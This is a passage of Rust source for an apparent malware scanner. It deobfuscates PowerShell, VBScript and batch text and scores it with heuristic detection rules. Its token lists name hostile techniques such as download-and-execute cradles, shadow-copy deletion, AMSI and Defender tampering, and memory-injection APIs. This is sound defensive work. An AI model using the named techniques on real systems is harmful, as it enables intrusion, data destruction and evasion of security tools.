use std::path::Path;

use crate::ml::{evaluate_stage2_laya, score_lolbin_anomaly};
use crate::util::score_findings;
use crate::verdict::{Category, Finding};

const EXECUTABLE_EXTS: &[&str] = &[
    "exe", "dll", "sys", "scr", "com", "cpl", "ocx", "drv", "efi", "pyd", "mui",
];

const SCRIPT_EXTS: &[&str] = &[
    "ps1", "psm1", "psd1", "bat", "cmd", "vbs", "vbe", "js", "jse", "hta", "wsf", "wsh", "lnk",
    "reg",
];

const DOCUMENT_OR_MEDIA_EXTS: &[&str] = &[
    "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx", "txt", "rtf", "csv", "jpg", "jpeg", "png",
    "gif", "bmp", "webp", "mp3", "mp4", "wav", "avi", "mkv", "mov",
];

/// Non-executable compiled source/doc/config extensions exempt from heuristic script scoring
/// (exact SHA-256 and signature matching still scan these files).
const NON_EXEC_SOURCE_EXTS: &[&str] = &[
    "rs", "c", "cc", "cpp", "cxx", "h", "hpp", "go", "java", "kt", "cs", "swift", "md", "rst",
    "toml", "yaml", "yml", "json", "lock", "css", "scss", "sql", "xml", "cdxml", "ps1xml", "xsd",
    "mof",
];

pub fn is_script_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| SCRIPT_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

fn is_non_exec_source_extension(path: &Path) -> bool {
    ext_lower(path)
        .map(|e| NON_EXEC_SOURCE_EXTS.contains(&e.as_str()))
        .unwrap_or(false)
}

/// Checks filename tricks (RLO Unicode spoofing, double extensions) and magic-vs-extension mismatch.
pub fn analyze_file_spoofing(path: &Path, is_pe_magic: bool, out: &mut Vec<Finding>) {
    let file_name = path
        .file_name()
        .map(|n| n.to_string_lossy())
        .unwrap_or_default();

    // 1. Right-to-Left Override (U+202E) extension masquerading.
    if file_name.contains('\u{202E}') || file_name.contains('\u{202D}') {
        out.push(
            Finding::new(
                "SPOOF.RLO_FILENAME",
                Category::FileSpoof,
                75,
                "Filename contains Unicode BiDi/RLO control character used to spoof extensions",
            )
            .with_mitre("T1036.002"),
        );
    }

    // 2. Double-extension social engineering (e.g. invoice.pdf.exe, report.doc.vbs).
    let lower_name = file_name.to_ascii_lowercase();
    let parts: Vec<&str> = lower_name.split('.').collect();
    if parts.len() >= 3 {
        let last = parts[parts.len() - 1];
        let prev = parts[parts.len() - 2];
        let last_dangerous = EXECUTABLE_EXTS.contains(&last) || SCRIPT_EXTS.contains(&last);
        let prev_decoy = DOCUMENT_OR_MEDIA_EXTS.contains(&prev);
        if last_dangerous && prev_decoy {
            out.push(Finding::new(
                "SPOOF.DOUBLE_EXTENSION",
                Category::FileSpoof,
                45,
                format!("Executable/script disguised with decoy double extension '.{prev}.{last}'"),
            ));
        }
    }

    // 3. PE binary disguised under a document/media extension (e.g. MZ/PE named invoice.pdf).
    if is_pe_magic
        && let Some(ext) = ext_lower(path)
        && DOCUMENT_OR_MEDIA_EXTS.contains(&ext.as_str())
    {
        out.push(Finding::new(
            "SPOOF.PE_AS_DOCUMENT",
            Category::FileSpoof,
            60,
            format!("Windows PE executable masquerading with '.{ext}' extension"),
        ));
    }
}

/// Unescapes `\xNN` and `\u00NN` printable-ASCII string escapes used to hide JS/VBS/HTA/PS payloads.
/// Returns `(unescaped_text, escaped_alnum_count)`.
fn unescape_hex_unicode_literals(text: &str) -> (String, usize) {
    let bytes = text.as_bytes();
    if !bytes.contains(&b'\\') {
        return (text.to_string(), 0);
    }
    let mut out = String::with_capacity(text.len());
    let mut obf_alnum = 0usize;
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'\\' && i + 3 < bytes.len() && (bytes[i + 1] == b'x' || bytes[i + 1] == b'X')
            && let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 2]), hex_nibble(bytes[i + 3]))
        {
            let v = (hi << 4) | lo;
            if (0x20..=0x7E).contains(&v) {
                if v.is_ascii_alphanumeric() {
                    obf_alnum += 1;
                }
                out.push(v as char);
                i += 4;
                continue;
            }
        } else if bytes[i] == b'\\'
            && i + 5 < bytes.len()
            && (bytes[i + 1] == b'u' || bytes[i + 1] == b'U')
            && bytes[i + 2] == b'0'
            && bytes[i + 3] == b'0'
            && let (Some(hi), Some(lo)) = (hex_nibble(bytes[i + 4]), hex_nibble(bytes[i + 5]))
        {
            let v = (hi << 4) | lo;
            if (0x20..=0x7E).contains(&v) {
                if v.is_ascii_alphanumeric() {
                    obf_alnum += 1;
                }
                out.push(v as char);
                i += 6;
                continue;
            }
        }
        let ch = text[i..].chars().next().unwrap_or('\0');
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, obf_alnum)
}

/// Folds inline `Chr(N)`, `ChrW(N)`, and `[char]N` character-code constructions across VBScript,
/// PowerShell, and HTA (e.g. `Chr(112)&Chr(111)&Chr(119)` -> `pow`). Returns `(folded, count)`.
fn fold_inline_char_calls(text: &str) -> (String, usize) {
    let low = text.to_ascii_lowercase();
    if !low.contains("chr(") && !low.contains("chrw(") && !low.contains("[char]") {
        return (text.to_string(), 0);
    }
    let bytes = text.as_bytes();
    let lb = low.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut folded = 0usize;
    let mut last_was_folded = false;
    let mut i = 0usize;

    while i < bytes.len() {
        // Strip `&` / `+` / whitespace glue between consecutive folded chars OR adjacent quoted string literals.
        if last_was_folded {
            let mut j = i;
            while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                j += 1;
            }
            if j < bytes.len() && (bytes[j] == b'&' || bytes[j] == b'+') {
                let mut k = j + 1;
                while k < bytes.len() && matches!(bytes[k], b' ' | b'\t') {
                    k += 1;
                }
                if lb[k..].starts_with(b"chr(")
                    || lb[k..].starts_with(b"chrw(")
                    || lb[k..].starts_with(b"[char]")
                {
                    i = k;
                    continue;
                }
                if k < bytes.len() && (bytes[k] == b'"' || bytes[k] == b'\'') {
                    i = k + 1;
                    last_was_folded = false;
                    continue;
                }
            }
        }
        // Also strip closing quote + `&`/`+` directly before `Chr(`/`ChrW(`/`[char]`.
        if (bytes[i] == b'"' || bytes[i] == b'\'') && i + 1 < bytes.len() {
            let mut j = i + 1;
            while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                j += 1;
            }
            if j < bytes.len() && (bytes[j] == b'&' || bytes[j] == b'+') {
                let mut k = j + 1;
                while k < bytes.len() && matches!(bytes[k], b' ' | b'\t') {
                    k += 1;
                }
                if lb[k..].starts_with(b"chr(")
                    || lb[k..].starts_with(b"chrw(")
                    || lb[k..].starts_with(b"[char]")
                {
                    i = k;
                    continue;
                }
            }
        }

        let parsed: Option<(u8, usize)> = if lb[i..].starts_with(b"chr(") || lb[i..].starts_with(b"chrw(") {
            let open = if lb[i + 3] == b'(' { i + 4 } else { i + 5 };
            let mut j = open;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            let ns = j;
            while j < bytes.len() && bytes[j].is_ascii_digit() {
                j += 1;
            }
            let ne = j;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            if ne > ns
                && j < bytes.len()
                && bytes[j] == b')'
                && let Ok(v) = text[ns..ne].parse::<u32>()
                && (9..=126).contains(&v)
            {
                Some((v as u8, j + 1))
            } else {
                None
            }
        } else if lb[i..].starts_with(b"[char]") {
            let mut j = i + 6;
            while j < bytes.len() && bytes[j].is_ascii_whitespace() {
                j += 1;
            }
            let ns = j;
            while j < bytes.len() && bytes[j].is_ascii_digit() {
                j += 1;
            }
            if j > ns
                && let Ok(v) = text[ns..j].parse::<u32>()
                && (9..=126).contains(&v)
            {
                Some((v as u8, j))
            } else {
                None
            }
        } else {
            None
        };

        if let Some((ch_byte, next_i)) = parsed {
            out.push(ch_byte as char);
            folded += 1;
            last_was_folded = true;
            i = next_i;
        } else {
            let ch = text[i..].chars().next().unwrap_or('\0');
            out.push(ch);
            if !matches!(ch, ' ' | '\t') {
                last_was_folded = false;
            }
            i += ch.len_utf8();
        }
    }
    (out, folded)
}

/// Evaluates PowerShell literal `-f` format expressions (e.g. `"{1}{0}" -f 'ex','i'` -> `"iex"`).
fn fold_ps_format_strings(text: &str) -> (String, usize) {
    let low = text.to_ascii_lowercase();
    if !low.contains("-f") || !text.contains('{') {
        return (text.to_string(), 0);
    }
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut folded = 0usize;
    let mut i = 0usize;

    let parse_quoted = |pos: usize| -> Option<(String, usize)> {
        if pos >= bytes.len() || (bytes[pos] != b'"' && bytes[pos] != b'\'') {
            return None;
        }
        let q = bytes[pos];
        let mut j = pos + 1;
        while j < bytes.len() && bytes[j] != q {
            if bytes[j] == b'`' && j + 1 < bytes.len() {
                j += 2;
            } else {
                j += 1;
            }
        }
        if j < bytes.len() && bytes[j] == q {
            Some((text[pos + 1..j].to_string(), j + 1))
        } else {
            None
        }
    };

    while i < bytes.len() {
        if (bytes[i] == b'"' || bytes[i] == b'\'')
            && let Some((fmt_str, after_fmt)) = parse_quoted(i)
            && fmt_str.contains('{')
            && fmt_str.len() <= 256
        {
            let mut j = after_fmt;
            while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                j += 1;
            }
            if j + 2 <= bytes.len()
                && bytes[j] == b'-'
                && (bytes[j + 1] == b'f' || bytes[j + 1] == b'F')
                && (j + 2 == bytes.len() || bytes[j + 2].is_ascii_whitespace())
            {
                j += 2;
                let mut args = Vec::new();
                while j < bytes.len() && args.len() < 16 {
                    while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                        j += 1;
                    }
                    let Some((arg, next_j)) = parse_quoted(j) else { break };
                    args.push(arg);
                    j = next_j;
                    while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                        j += 1;
                    }
                    if j < bytes.len() && bytes[j] == b',' {
                        j += 1;
                    } else {
                        break;
                    }
                }
                if !args.is_empty() {
                    let mut resolved = fmt_str;
                    for (idx, val) in args.iter().enumerate() {
                        resolved = resolved.replace(&format!("{{{idx}}}"), val);
                    }
                    out.push('"');
                    out.push_str(&resolved);
                    out.push('"');
                    folded += 1;
                    i = j;
                    continue;
                }
            }
        }
        let ch = text[i..].chars().next().unwrap_or('\0');
        out.push(ch);
        i += ch.len_utf8();
    }
    (out, folded)
}

/// Collapses adjacent quoted string literal concatenations (`'ht'+'tp://'`, `"WScript" & "." & "Shell"`).
fn fold_adjacent_string_concat(text: &str) -> String {
    let bytes = text.as_bytes();
    let mut out = String::with_capacity(text.len());
    let mut i = 0usize;
    while i < bytes.len() {
        if bytes[i] == b'"' || bytes[i] == b'\'' {
            let q = bytes[i];
            let mut j = i + 1;
            while j < bytes.len() && matches!(bytes[j], b' ' | b'\t') {
                j += 1;
            }
            if j < bytes.len() && (bytes[j] == b'+' || bytes[j] == b'&') {
                let mut k = j + 1;
                while k < bytes.len() && matches!(bytes[k], b' ' | b'\t') {
                    k += 1;
                }
                if k < bytes.len() && bytes[k] == q {
                    i = k + 1;
                    continue;
                }
            }
        }
        let ch = text[i..].chars().next().unwrap_or('\0');
        out.push(ch);
        i += ch.len_utf8();
    }
    out
}

/// Inlines simple constant string variable assignments in PowerShell (`$a='Net.'; "$a$b"`) and
/// Batch (`set a=powershell; %a%`) to defeat variable-splicing obfuscation cleanly.
fn inline_simple_script_vars(text: &str) -> String {
    if text.len() > 256 * 1024 || (!text.contains('$') && !text.contains('%')) {
        return text.to_string();
    }
    let mut ps_vars: Vec<(String, String)> = Vec::new();
    let mut bat_vars: Vec<(String, String)> = Vec::new();

    for stmt in text.split(['\n', ';', '&']) {
        let s = stmt.trim();
        if let Some(rest) = s.strip_prefix('$')
            && let Some((lhs, rhs)) = rest.split_once('=')
        {
            let name = lhs.trim();
            let rhs = rhs.trim();
            if !name.is_empty()
                && name.len() <= 24
                && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                && ((rhs.starts_with('\'') && rhs.ends_with('\''))
                    || (rhs.starts_with('"') && rhs.ends_with('"')))
                && rhs.len() >= 3
                && rhs.len() <= 130
                && !rhs[1..rhs.len() - 1].contains('$')
                && ps_vars.len() < 48
            {
                let val = rhs[1..rhs.len() - 1].to_string();
                let key = format!("${name}");
                if !ps_vars.iter().any(|(k, _)| k.eq_ignore_ascii_case(&key)) {
                    ps_vars.push((key, val));
                }
            }
        } else if s.len() > 4 && s[..4].eq_ignore_ascii_case("set ") {
            let body = s[4..].trim().trim_matches('"');
            if let Some((lhs, rhs)) = body.split_once('=') {
                let name = lhs.trim();
                let val = rhs.trim();
                if !name.is_empty()
                    && name.len() <= 24
                    && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
                    && !val.is_empty()
                    && val.len() <= 128
                    && !val.contains('%')
                    && bat_vars.len() < 48
                {
                    let key = format!("%{name}%");
                    if !bat_vars.iter().any(|(k, _)| k.eq_ignore_ascii_case(&key)) {
                        bat_vars.push((key, val.to_string()));
                    }
                }
            }
        }
    }
    if ps_vars.is_empty() && bat_vars.is_empty() {
        return text.to_string();
    }
    // Replace longer variable names first so `$ab` is never partially mangled by `$a`.
    ps_vars.sort_by_key(|a| std::cmp::Reverse(a.0.len()));
    let mut out = text.to_string();
    for (k, v) in &ps_vars {
        let braced = format!("${{{}}}", &k[1..]);
        out = out.replace(&braced, v);
        // Only substitute `$name` when not followed by an identifier char (prevents `$a` matching `$abc`).
        let kb = k.as_bytes();
        let mut next = String::with_capacity(out.len());
        let ob = out.as_bytes();
        let mut i = 0;
        while i < ob.len() {
            if ob[i..].len() >= kb.len() && ob[i..i + kb.len()].eq_ignore_ascii_case(kb) {
                let after = ob.get(i + kb.len()).copied();
                let is_ident_cont = after.is_some_and(|c| c.is_ascii_alphanumeric() || c == b'_');
                let is_assign = after.is_some_and(|c| c == b'=')
                    || out[i + kb.len()..].trim_start().starts_with('=');
                if !is_ident_cont && !is_assign {
                    next.push_str(v);
                    i += kb.len();
                    continue;
                }
            }
            let ch = out[i..].chars().next().unwrap_or('\0');
            next.push(ch);
            i += ch.len_utf8();
        }
        out = next;
    }
    for (k, v) in &bat_vars {
        let kb = k.as_bytes();
        let mut next = String::with_capacity(out.len());
        let ob = out.as_bytes();
        let mut i = 0;
        while i < ob.len() {
            if ob[i..].len() >= kb.len() && ob[i..i + kb.len()].eq_ignore_ascii_case(kb) {
                next.push_str(v);
                i += kb.len();
            } else {
                let ch = out[i..].chars().next().unwrap_or('\0');
                next.push(ch);
                i += ch.len_utf8();
            }
        }
        out = next;
    }
    out
}

/// Strips PowerShell backtick (`` ` ``), cmd caret (`^`), `\xNN`/`\u00NN`, inline `Chr()`/`[char]`,
/// adjacent string literal concat, simple constant vars, and literal `-f` format-string obfuscation.
fn deobfuscate_script_text(text: &str) -> (String, usize, usize, usize) {
    let (unesc, obf_hex_escapes) = unescape_hex_unicode_literals(text);
    let (char_folded, obf_chars) = fold_inline_char_calls(&unesc);
    let concat_folded = fold_adjacent_string_concat(&char_folded);
    let var_folded = inline_simple_script_vars(&concat_folded);
    let (fmt_folded, obf_fmts) = fold_ps_format_strings(&var_folded);
    let mut out = String::with_capacity(fmt_folded.len());
    let mut obf_backticks = 0usize;
    let mut obf_carets = 0usize;
    let mut chars = fmt_folded.chars().peekable();
    let mut prev_alnum = false;
    while let Some(ch) = chars.next() {
        if ch == '`' {
            if let Some(&next) = chars.peek()
                && !matches!(next, '\r' | '\n')
            {
                let is_std_ps_esc = matches!(
                    next.to_ascii_lowercase(),
                    '0' | 'a' | 'b' | 'e' | 'f' | 'n' | 'r' | 't' | 'u' | 'v' | '`' | '"' | '\'' | '$'
                );
                if !is_std_ps_esc && next.is_ascii_alphabetic() {
                    obf_backticks += 1;
                }
                continue;
            }
        } else if ch == '^'
            && let Some(next) = chars.next()
        {
            if prev_alnum && next.is_ascii_alphanumeric() {
                obf_carets += 1;
            }
            prev_alnum = next.is_ascii_alphanumeric();
            out.push(next);
            continue;
        }
        prev_alnum = ch.is_ascii_alphanumeric();
        out.push(ch);
    }
    let obf_extra = obf_hex_escapes.saturating_add(obf_chars).saturating_add(obf_fmts * 4);
    (out, obf_backticks, obf_carets, obf_extra)
}

fn has_ascii_word(haystack: &str, word: &str) -> bool {
    let hb = haystack.as_bytes();
    let wb = word.as_bytes();
    let mut pos = 0;
    while let Some(rel) = haystack[pos..].find(word) {
        let start = pos + rel;
        let end = start + wb.len();
        let left_ok = start == 0 || !hb[start - 1].is_ascii_alphanumeric();
        let right_ok = end == hb.len() || !hb[end].is_ascii_alphanumeric();
        if left_ok && right_ok {
            return true;
        }
        pos = start + 1;
    }
    false
}

fn tokens_within_window(haystack: &str, a_tokens: &[&str], b_tokens: &[&str], max_dist: usize) -> bool {
    let find_positions = |toks: &[&str]| -> Vec<usize> {
        let mut out = Vec::new();
        for &tok in toks {
            let mut pos = 0;
            while let Some(rel) = haystack[pos..].find(tok) {
                let start = pos + rel;
                let end = start + tok.len();
                let hb = haystack.as_bytes();
                let need_wb = tok.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-');
                let ok = !need_wb
                    || ((start == 0 || !hb[start - 1].is_ascii_alphanumeric())
                        && (end == hb.len() || !hb[end].is_ascii_alphanumeric()));
                if ok {
                    out.push(start);
                }
                pos = start + 1;
                if out.len() >= 32 {
                    break;
                }
            }
        }
        out
    };
    let pa = find_positions(a_tokens);
    if pa.is_empty() {
        return false;
    }
    let pb = find_positions(b_tokens);
    pa.iter().any(|&a| pb.iter().any(|&b| a.abs_diff(b) <= max_dist))
}

/// Analyzes script files (and textual payloads) including backtick/caret deobfuscation and inline Base64 decoding.
pub fn analyze_script_content(path: &Path, data: &[u8], out: &mut Vec<Finding>) -> bool {
    if is_non_exec_source_extension(path) {
        return false;
    }
    let by_ext = is_script_extension(path);
    let looks_text = looks_like_text(data);
    if !by_ext && !looks_text {
        return false;
    }

    // For scripts <= 1 MiB decode directly; for larger padded scripts (up to 32 MiB), run a
    // padding-compacting pass across the ENTIRE file (strips comments, blank lines, and repeated
    // junk lines so payloads hidden anywhere—head, middle, or tail—are always exposed).
    const MAX_SCRIPT_BYTES: usize = 1024 * 1024;
    let text: std::borrow::Cow<'_, str> = if data.len() > MAX_SCRIPT_BYTES {
        std::borrow::Cow::Owned(compact_padded_script(data, MAX_SCRIPT_BYTES))
    } else {
        decode_script_bytes(data)
    };
    let (deobf, raw_backticks, raw_carets, raw_hex_esc) = deobfuscate_script_text(&text);
    let lower = deobf.to_ascii_lowercase();

    // If not a script extension, require at least one script-host token before running heuristics.
    if !by_ext {
        let has_script_marker = [
            "powershell",
            "invoke-expression",
            "invoke-restmethod",
            "wscript.shell",
            "mshta",
            "vssadmin",
            "certutil",
            "set-mppreference",
            "frombase64string",
        ]
        .iter()
        .any(|m| lower.contains(m));
        if !has_script_marker {
            return false;
        }
    }

    score_script_text(&lower, "", raw_backticks, raw_carets, raw_hex_esc, out);

    // If deobfuscation (variable splicing, string concat, Chr(), -f, escapes) unmasked a dangerous
    // API/cmdlet that was deliberately split apart in the raw source, award obfuscation score once.
    if !out.is_empty() && !out.iter().any(|f| f.rule_id == "SCRIPT.BACKTICK_OBFUSCATION") {
        let raw_lower = text.to_ascii_lowercase();
        const UNMASKED_TOKENS: &[&str] = &[
            "downloadstring", "downloadfile", "net.webclient", "invoke-expression",
            "frombase64string", "wscript.shell", "xmlhttp", "adodb.stream",
            "amsiutils", "set-mppreference", "virtualalloc", "powershell",
        ];
        if UNMASKED_TOKENS.iter().any(|t| lower.contains(t) && !raw_lower.contains(t)) {
            out.push(
                Finding::new(
                    "SCRIPT.TOKEN_SPLICE_OBFUSCATION",
                    Category::ScriptHeuristic,
                    25,
                    "High-risk command or API name was split/obfuscated and reconstructed at runtime",
                )
                .with_mitre("T1027"),
            );
        }
    }

    // Stage-1 Pure-Rust LOLBin Autoencoder catches novel/unseen structural obfuscation.
    if let Some(ae_finding) = score_lolbin_anomaly(&text) {
        out.push(ae_finding);
    }

    // Extract & decode Base64 blobs (handles UTF-16LE `-enc`, UTF-8, and Gzip/Deflate-packed stagers).
    let allow_raw_deflate = lower.contains("deflatestream");
    for decoded in extract_decoded_base64_with_opts(&deobf, allow_raw_deflate) {
        let (dec_deobf, db, dc, dh) = deobfuscate_script_text(&decoded);
        let dec_lower = dec_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&dec_lower, "[decoded-b64] ", db, dc, dh, out);
        if out.len() > before {
            out.push(Finding::new(
                "SCRIPT.OBFUSCATED_BASE64_PAYLOAD",
                Category::ScriptHeuristic,
                25,
                "Suspicious commands concealed inside Base64-encoded payload",
            ));
            break;
        }
    }

    // Decode Invoke-Obfuscation decimal `[int[]]/[byte[]]->[char]` array payloads and re-score.
    if let Some(char_decoded) = extract_char_array_payload(&deobf) {
        let (c_deobf, cb, cc, ch) = deobfuscate_script_text(&char_decoded);
        let c_lower = c_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&c_lower, "[decoded-char] ", cb, cc, ch, out);
        if out.len() > before
            || ["http://", "https://", "irm ", "iex", "powershell", "cmd.exe"]
                .iter()
                .any(|k| c_lower.contains(k))
        {
            out.push(
                Finding::new(
                    "SCRIPT.CHAR_ARRAY_OBFUSCATION",
                    Category::ScriptHeuristic,
                    35,
                    "Script reconstructs command/URL from numeric [char] array",
                )
                .with_mitre("T1027"),
            );
        }
    }

    // Decode hex-encoded script payloads (contiguous hex runs or 0xXX/\xXX byte sequences).
    for hex_decoded in extract_decoded_hex_payloads(&deobf) {
        let (h_deobf, hb, hc, hh) = deobfuscate_script_text(&hex_decoded);
        let h_lower = h_deobf.to_ascii_lowercase();
        let before = out.len();
        score_script_text(&h_lower, "[decoded-hex] ", hb, hc, hh, out);
        if out.len() > before {
            out.push(
                Finding::new(
                    "SCRIPT.OBFUSCATED_HEX_PAYLOAD",
                    Category::ScriptHeuristic,
                    25,
                    "Suspicious commands concealed inside hex-encoded payload",
                )
                .with_mitre("T1027"),
            );
            break;
        }
    }

    // Recover reversed-string obfuscation across PowerShell, VBScript (`StrReverse`), and JS (`.reverse()`).
    let has_reverse_idiom = lower.contains("[-1..-")
        || lower.contains("::reverse(")
        || lower.contains("strreverse(")
        || lower.contains(".reverse()");
    if has_reverse_idiom && lower.len() <= 64 * 1024 {
        let reversed: String = lower.chars().rev().collect();
        let before = out.len();
        score_script_text(&reversed, "[reversed] ", 0, 0, 0, out);
        if out.len() > before {
            out.push(
                Finding::new(
                    "SCRIPT.REVERSED_PAYLOAD",
                    Category::ScriptHeuristic,
                    25,
                    "Suspicious commands concealed via string reversal obfuscation",
                )
                .with_mitre("T1027"),
            );
        }
    }

    // Optional Stage-2 local Laya semantic tie-breaker (only fires on gray-zone 30..=69 verdicts
    // when user explicitly sets RUBBER_LAYA_URL=http://127.0.0.1:<port>/score).
    if let Ok(laya_url) = std::env::var("RUBBER_LAYA_URL") {
        let cur_score = score_findings(out);
        if let Some(laya_finding) = evaluate_stage2_laya(&laya_url, &deobf, cur_score) {
            out.push(laya_finding);
        }
    }

    true
}

/// Token-based PowerShell CLI flag counter handling ALL unambiguous PowerShell prefix flags
/// (`-e`/`-ec`/`-en`/`-enc`, `-w 1`/`-w h`/`-win hid`, `-ep b`/`-ex u`, `-nop`/`-noni`, `/` prefix).
pub(crate) fn count_ps_stealth_flags(lower: &str) -> (usize, bool) {
    let toks: Vec<&str> = lower.split_whitespace().collect();
    let (mut has_enc, mut has_win, mut has_ep, mut has_nop) = (false, false, false, false);
    for i in 0..toks.len() {
        let raw = toks[i].trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | '(' | ')'));
        let Some(flag) = raw.strip_prefix('-').or_else(|| raw.strip_prefix('/')) else { continue };
        let next = toks
            .get(i + 1)
            .map(|t| t.trim_matches(|c: char| matches!(c, '"' | '\'' | ';' | '(' | ')')))
            .unwrap_or("");
        if flag == "e"
            || flag == "ec"
            || flag == "en"
            || (flag.len() >= 3 && "encodedcommand".starts_with(flag))
        {
            has_enc = true;
        } else if (flag == "w" || (flag.len() >= 2 && "windowstyle".starts_with(flag)))
            && (next == "1" || (!next.is_empty() && "hidden".starts_with(next)))
        {
            has_win = true;
        } else if (flag == "ep" || (flag.len() >= 2 && "executionpolicy".starts_with(flag)))
            && !next.is_empty()
            && ("bypass".starts_with(next) || "unrestricted".starts_with(next))
        {
            has_ep = true;
        } else if (flag.len() >= 3 && "noprofile".starts_with(flag))
            || (flag.len() >= 4 && "noninteractive".starts_with(flag))
        {
            has_nop = true;
        }
    }
    let count = usize::from(has_enc) + usize::from(has_win) + usize::from(has_ep) + usize::from(has_nop);
    (count, has_enc)
}

fn score_script_text(
    lower: &str,
    prefix: &str,
    backticks: usize,
    carets: usize,
    hex_escapes: usize,
    out: &mut Vec<Finding>,
) {
    let mut push = |id: &str, score: u32, detail: &str, mitre: Option<&str>| {
        let mut f = Finding::new(id, Category::ScriptHeuristic, score, format!("{prefix}{detail}"));
        if let Some(m) = mitre {
            f = f.with_mitre(m);
        }
        out.push(f);
    };

    // 1. Ransomware / shadow-copy & recovery destruction.
    let destroys_recovery = (lower.contains("vssadmin") && lower.contains("delete") && lower.contains("shadow"))
        || (lower.contains("shadowcopy") && lower.contains("delete"))
        || (lower.contains("bcdedit") && lower.contains("recoveryenabled") && lower.contains("no"))
        || (lower.contains("wbadmin") && lower.contains("delete") && lower.contains("catalog"));
    if destroys_recovery {
        push("SCRIPT.SHADOWCOPY_DELETE", 70, "Attempts to delete Volume Shadow Copies or disable Windows recovery", Some("T1490"));
    }

    // 2. Download-and-execute cradle (word-bounded + 400-char proximity window including actual
    // network/URL context so manifest files with `HelpInfoURI = 'https://...'` never false-positive).
    const EXEC_TOKENS: &[&str] = &["iex", "invoke-expression", "start-process", "saps", "wscript.shell", "shellexecute"];
    const DOWNLOAD_TOKENS: &[&str] = &[
        ".downloadstring(", ".downloadstring\".invoke(", "downloadstring", ".downloadfile(",
        "net.webclient", "invoke-webrequest", "invoke-restmethod", "irm", "iwr",
        "bitsadmin", "certutil", "xmlhttp", "adodb.stream",
    ];
    const NET_CONTEXT: &[&str] = &[
        "http://", "https://", "net.webclient", ".downloadstring(", "downloadstring",
        ".downloadfile(", "urlcache", "bitsadmin", "xmlhttp",
    ];
    if tokens_within_window(lower, DOWNLOAD_TOKENS, EXEC_TOKENS, 450)
        && tokens_within_window(lower, NET_CONTEXT, EXEC_TOKENS, 450)
    {
        push("SCRIPT.DOWNLOAD_CRADLE", 55, "Contains remote download-and-execute cradle", Some("T1059.001"));
    } else if has_ascii_word(lower, "certutil")
        && (lower.contains("urlcache") || lower.contains("-decode") || lower.contains("/decode"))
    {
        push("SCRIPT.LOLBIN_CERTUTIL", 45, "Uses certutil -urlcache / -decode LOLBin staging technique", Some("T1105"));
    } else if has_ascii_word(lower, "mshta") && (lower.contains("http://") || lower.contains("https://")) {
        push("SCRIPT.LOLBIN_MSHTA", 50, "Uses mshta remote script execution LOLBin", Some("T1218.005"));
    }

    // 2b. WSH ActiveXObject / CreateObject dropper chain (ADODB.Stream + SaveToFile + WScript.Shell/XMLHTTP).
    if (lower.contains("activexobject") || lower.contains("createobject"))
        && lower.contains("adodb.stream")
        && lower.contains("savetofile")
        && (lower.contains("xmlhttp") || lower.contains("wscript.shell"))
    {
        push(
            "SCRIPT.WSH_ACTIVEX_DROPPER",
            40,
            "WSH script drops binary payload via ADODB.Stream SaveToFile and ActiveX/COM host",
            Some("T1059.007"),
        );
    }

    // 2c. Compressed Base64 in-memory loader (GzipStream / DeflateStream + FromBase64String + exec).
    if (lower.contains("gzipstream") || lower.contains("deflatestream"))
        && lower.contains("frombase64string")
        && (has_ascii_word(lower, "iex")
            || lower.contains("invoke-expression")
            || lower.contains("streamreader"))
    {
        push(
            "SCRIPT.COMPRESSED_LOADER",
            55,
            "In-memory Gzip/Deflate Base64 decompression loader pattern",
            Some("T1027.002"),
        );
    }

    // 2d. Invoke-Obfuscation environment-variable character indexing (e.g. `$env:ComSpec[4,15,25]-join''`).
    if (lower.contains("$env:comspec[")
        || lower.contains("$env:public[")
        || lower.contains("$env:windir[")
        || lower.contains("shellid["))
        && lower.contains("-join")
    {
        push(
            "SCRIPT.ENV_CHAR_INDEX_OBF",
            45,
            "Environment-variable character indexing used to obfuscate command execution",
            Some("T1027"),
        );
    }

    // 2e. Inline FromBase64String piped/passed directly to IEX/Invoke-Expression without `-enc`.
    if lower.contains("frombase64string(")
        && tokens_within_window(lower, &["frombase64string("], &["iex", "invoke-expression"], 400)
    {
        push(
            "SCRIPT.B64_INMEMORY_EXEC",
            55,
            "Inline Base64 decoding passed directly to PowerShell execution",
            Some("T1027"),
        );
    }

    // 2f. Fileless C#/PInvoke in-memory shellcode/injection loader (Add-Type / DllImport + Win32 injection APIs).
    let has_pinvoke_host = lower.contains("add-type")
        || lower.contains("dllimport")
        || lower.contains("getdelegateforfunctionpointer")
        || lower.contains("definepinvokemethod");
    if has_pinvoke_host {
        let inj_apis = [
            "virtualalloc", "virtualprotect", "writeprocessmemory", "createthread",
            "createremotethread", "ntallocatevirtualmemory", "queueuserapc", "rtlmovememory",
        ]
        .iter()
        .filter(|api| lower.contains(**api))
        .count();
        if inj_apis >= 2 {
            push(
                "SCRIPT.FILELESS_PINVOKE_INJECTOR",
                75,
                &format!("Fileless P/Invoke script imports {inj_apis} Win32 memory-injection APIs"),
                Some("T1055"),
            );
        }
    }

    // 3. Disabling Windows Defender / firewall / event logs / tampering with AV exclusions or AMSI.
    let tampers_av = (lower.contains("set-mppreference") && lower.contains("disablerealtimemonitoring"))
        || (lower.contains("add-mppreference") && lower.contains("exclusionpath"))
        || (lower.contains("set-netfirewallprofile") && lower.contains("false"))
        || lower.contains("clear-eventlog")
        || (lower.contains("amsiutils") && lower.contains("setvalue"));
    if tampers_av {
